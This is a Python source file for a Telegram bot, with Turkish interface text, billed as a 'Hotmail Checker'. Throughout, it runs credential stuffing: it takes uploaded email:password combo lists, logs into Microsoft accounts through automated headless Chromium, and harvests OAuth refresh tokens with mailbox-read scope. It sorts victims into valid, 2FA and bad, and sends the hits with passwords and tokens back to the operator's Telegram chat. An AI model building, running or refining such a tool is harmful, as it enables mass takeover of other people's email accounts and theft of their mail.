import os
import sys
import json
import time
import threading
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed
from playwright.sync_api import sync_playwright, TimeoutError as PWTimeout

BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
ADMIN_ID = int(os.environ.get("ADMIN_ID", "0"))

CLIENT_ID = "9e5f94bc-e8a4-4e73-b8be-63364c29d753"
AUTHORITY = "https://login.microsoftonline.com/consumers"
SCOPE = "https://graph.microsoft.com/Mail.Read offline_access"
REDIRECT = "https://login.microsoftonline.com/common/oauth2/nativeclient"
GRAPH_ME = "https://graph.microsoft.com/v1.0/me"
TOKEN_URL = f"{AUTHORITY}/oauth2/v2.0/token"

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
      "AppleWebKit/537.36 (KHTML, like Gecko) "
      "Chrome/120.0.0.0 Safari/537.36")

CHROMIUM_ARGS = [
    "--no-sandbox",
    "--disable-dev-shm-usage",
    "--disable-gpu",
    "--single-process",
    "--no-zygote",
    "--disable-extensions",
    "--disable-background-networking",
    "--disable-sync",
    "--disable-default-apps",
    "--mute-audio",
    "--no-first-run",
    "--disable-setuid-sandbox",
    "--disable-accelerated-2d-canvas",
    "--disable-web-security",
    "--js-flags=--max-old-space-size=128",
]

state = {
    "running": False, "stop": False, "threads": 1,
    "checked": 0, "total": 0, "valid": 0, "bad": 0,
    "twofa": 0, "errors": 0, "hits": [], "twofa_list": [],
    "msg_id": None, "chat_id": None,
}
lock = threading.Lock()

def tg(method, **params):
    try:
        r = requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/{method}",
                          data=params, timeout=20)
        return r.json()
    except Exception:
        return {"ok": False}

def send(chat_id, text, kb=None):
    p = {"chat_id": chat_id, "text": text}
    if kb:
        p["reply_markup"] = json.dumps(kb)
    return tg("sendMessage", **p)

def edit(chat_id, msg_id, text):
    tg("editMessageText", chat_id=chat_id, message_id=msg_id, text=text)

def get_file(file_id):
    r = tg("getFile", file_id=file_id)
    if not r.get("ok"):
        return None
    path = r["result"]["file_path"]
    url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{path}"
    try:
        return requests.get(url, timeout=60).text
    except Exception:
        return None

def send_doc(chat_id, filename, content):
    files = {"document": (filename, content.encode())}
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument",
                  data={"chat_id": chat_id}, files=files, timeout=60)

def parse_combos(text):
    out, seen = [], set()
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#") or ":" not in line:
            continue
        email, pw = line.split(":", 1)
        email = email.strip(); pw = pw.strip()
        if "@" not in email or not pw:
            continue
        if email.lower() in seen:
            continue
        seen.add(email.lower())
        out.append((email, pw))
    return out

def exchange_code(code):
    try:
        r = requests.post(TOKEN_URL, data={
            "client_id": CLIENT_ID,
            "grant_type": "authorization_code",
            "code": code,
            "redirect_uri": REDIRECT,
            "scope": SCOPE,
        }, timeout=20)
        if r.status_code == 200:
            return r.json().get("refresh_token")
    except Exception:
        pass
    return None

def check_refresh(rt):
    try:
        r = requests.post(TOKEN_URL, data={
            "client_id": CLIENT_ID,
            "grant_type": "refresh_token",
            "refresh_token": rt,
            "scope": SCOPE,
        }, timeout=20)
        if r.status_code != 200:
            return "bad", ""
        access = r.json().get("access_token")
        me = requests.get(GRAPH_ME, headers={"Authorization": f"Bearer {access}"},
                          timeout=20)
        if me.status_code == 200:
            return "valid", me.json().get("userPrincipalName", "")
        return "bad", ""
    except Exception:
        return "error:net", ""


class CheckerSession:
    """Tek tarayici acar, her hesap icin yeni context kullanir."""
    def __init__(self):
        self.pw = None
        self.browser = None

    def start(self):
        self.pw = sync_playwright().start()
        self.browser = self.pw.chromium.launch(
            headless=True,
            args=CHROMIUM_ARGS,
        )

    def stop(self):
        try:
            if self.browser:
                self.browser.close()
        except Exception:
            pass
        try:
            if self.pw:
                self.pw.stop()
        except Exception:
            pass

    def login(self, email, password, timeout=45000):
        ctx = None
        page = None
        try:
            ctx = self.browser.new_context(
                user_agent=UA, locale="en-US",
                viewport={"width": 1280, "height": 800},
            )
            page = ctx.new_page()
            page.set_default_timeout(timeout)

            auth_url = (f"{AUTHORITY}/oauth2/v2.0/authorize"
                        f"?client_id={CLIENT_ID}&response_type=code"
                        f"&redirect_uri={REDIRECT}"
                        f"&scope={SCOPE.replace(' ', '%20')}&prompt=login")

            page.goto(auth_url, timeout=timeout, wait_until="domcontentloaded")

            try:
                page.wait_for_selector(
                    'input[type="email"], input[name="loginfmt"]',
                    timeout=20000,
                )
            except PWTimeout:
                return "error:no_email_field", None

            page.fill('input[type="email"], input[name="loginfmt"]', email)
            page.click('input[type="submit"], button[type="submit"]')
            page.wait_for_timeout(2000)

            # Hatali email kontrolu
            body = page.content().lower()
            if "account doesn't exist" in body or "couldn't find" in body:
                return "bad", None

            try:
                page.wait_for_selector(
                    'input[type="password"], input[name="passwd"]',
                    timeout=20000,
                )
            except PWTimeout:
                body = page.content().lower()
                if "password is incorrect" in body:
                    return "bad", None
                return "error:no_pass_field", None

            page.fill('input[type="password"], input[name="passwd"]', password)
            page.click('input[type="submit"], button[type="submit"]')
            page.wait_for_timeout(3500)

            url = page.url
            body = page.content().lower()

            if "nativeclient" in url and "code=" in url:
                from urllib.parse import urlparse, parse_qs
                code = parse_qs(urlparse(url).query).get("code", [None])[0]
                if code:
                    rt = exchange_code(code)
                    return ("valid", rt) if rt else ("error:token", None)
                return "error:no_code", None

            twofa = ["verify your identity", "approve sign in", "enter code",
                     "help us protect", "identity/confirm", "recover?mkt",
                     "email/confirm", "proofup", "kmsi"]
            if any(m in body for m in twofa) or "identity/confirm" in url:
                return "2fa", None

            bad = ["password is incorrect", "account doesn't exist",
                   "couldn't find", "wrong password",
                   "your account or password is incorrect"]
            if any(m in body for m in bad):
                return "bad", None

            return "bad", None

        except PWTimeout:
            return "error:timeout", None
        except Exception as e:
            return f"error:{type(e).__name__}", None
        finally:
            try:
                if page:
                    page.close()
            except Exception:
                pass
            try:
                if ctx:
                    ctx.close()
            except Exception:
                pass


def run_scan(chat_id, accounts):
    with lock:
        state.update({
            "running": True, "stop": False, "checked": 0,
            "total": len(accounts), "valid": 0, "bad": 0,
            "twofa": 0, "errors": 0, "hits": [], "twofa_list": [],
            "chat_id": chat_id,
        })
        threads = state["threads"]

    msg = send(chat_id, f"⚡ Tarama başladı\nToplam: {len(accounts)}\nThread: {threads}")
    with lock:
        state["msg_id"] = msg.get("result", {}).get("message_id")

    session = CheckerSession()
    try:
        session.start()
        send(chat_id, "🌐 Tarayıcı hazır, taranıyor...")
    except Exception as e:
        send(chat_id, f"❌ Tarayıcı açılamadı: {e}")
        with lock:
            state["running"] = False
        return

    def worker(acc):
        if state["stop"]:
            return
        email, pw = acc
        status, rt = session.login(email, pw)
        with lock:
            if status == "valid":
                state["valid"] += 1
                state["hits"].append(f"{email}:{pw}:{rt}")
            elif status == "2fa":
                state["twofa"] += 1
                state["twofa_list"].append(f"{email}:{pw}")
            elif status.startswith("error"):
                state["errors"] += 1
            else:
                state["bad"] += 1
            state["checked"] += 1

    def progress():
        while True:
            time.sleep(5)
            with lock:
                if not state["running"]:
                    break
                c = state["checked"]; t = state["total"]
                v = state["valid"]; b = state["bad"]
                f = state["twofa"]; e = state["errors"]
                mid = state["msg_id"]; cid = state["chat_id"]
            pct = int(c / t * 100) if t else 0
            edit(cid, mid,
                 f"⚡ Tarama\n\n📊 {c}/{t} (%{pct})\n"
                 f"✔️ Valid: {v}\n🔒 2FA: {f}\n"
                 f"❌ Bad: {b}\n‼️ Hata: {e}\n\n/stop ile durdur")

    pt = threading.Thread(target=progress, daemon=True)
    pt.start()

    try:
        with ThreadPoolExecutor(max_workers=threads) as ex:
            futs = [ex.submit(worker, a) for a in accounts]
            for _ in as_completed(futs):
                pass
    finally:
        session.stop()

    with lock:
        state["running"] = False
        hits = list(state["hits"]); twofa = list(state["twofa_list"])
        v = state["valid"]; b = state["bad"]; f = state["twofa"]; e = state["errors"]

    if hits:
        send_doc(chat_id, "hits.txt", "\n".join(hits))
    if twofa:
        send_doc(chat_id, "2fa.txt", "\n".join(twofa))
    send(chat_id, f"✅ Bitti\n\nValid: {v}\n2FA: {f}\nBad: {b}\nHata: {e}")


def main_menu(chat_id):
    with lock:
        th = state["threads"]
    kb = {"inline_keyboard": [
        [{"text": f"⚙️ Thread: {th}", "callback_data": "thread"}],
    ]}
    send(chat_id, f"🔍 Hotmail Checker\n\nThread: {th}\n\nCombo dosyası gönder.", kb)


def thread_menu(chat_id):
    kb = {"inline_keyboard": [
        [{"text": "1", "callback_data": "th_1"},
         {"text": "2", "callback_data": "th_2"},
         {"text": "3", "callback_data": "th_3"}],
        [{"text": "4", "callback_data": "th_4"},
         {"text": "5", "callback_data": "th_5"},
         {"text": "8", "callback_data": "th_8"}],
        [{"text": "🔙 Geri", "callback_data": "menu"}],
    ]}
    send(chat_id, "⚙️ Thread seç:", kb)


def main():
    if not BOT_TOKEN:
        print("BOT_TOKEN yok"); sys.exit(1)
    offset = 0
    print("Bot başladı")
    while True:
        try:
            r = requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates",
                             params={"offset": offset, "timeout": 30}, timeout=35)
            data = r.json()
            if not data.get("ok"):
                time.sleep(3); continue
            for upd in data["result"]:
                offset = upd["update_id"] + 1
                if "callback_query" in upd:
                    cb = upd["callback_query"]
                    cid = cb["message"]["chat"]["id"]
                    d = cb["data"]
                    if d == "menu":
                        main_menu(cid)
                    elif d == "thread":
                        thread_menu(cid)
                    elif d.startswith("th_"):
                        with lock:
                            state["threads"] = int(d.split("_")[1])
                        send(cid, f"✅ Thread = {state['threads']}")
                        main_menu(cid)
                    continue
                if "message" not in upd:
                    continue
                msg = upd["message"]
                cid = msg["chat"]["id"]
                text = msg.get("text", "")
                if text == "/start":
                    main_menu(cid)
                elif text == "/stop":
                    with lock:
                        state["stop"] = True
                    send(cid, "⏹ Durduruluyor...")
                elif text == "/thread":
                    thread_menu(cid)
                elif "document" in msg:
                    if state["running"]:
                        send(cid, "⚠️ Zaten tarama var, /stop ile durdur.")
                        continue
                    content = get_file(msg["document"]["file_id"])
                    if not content:
                        send(cid, "❌ Dosya indirilemedi.")
                        continue
                    accounts = parse_combos(content)
                    if not accounts:
                        send(cid, "❌ Geçerli hesap yok.")
                        continue
                    send(cid, f"📂 {len(accounts)} hesap bulundu. Başlıyor...")
                    threading.Thread(target=run_scan, args=(cid, accounts),
                                     daemon=True).start()
        except Exception as e:
            print(f"[LOOP] {e}")
            time.sleep(5)


if __name__ == "__main__":
    main()
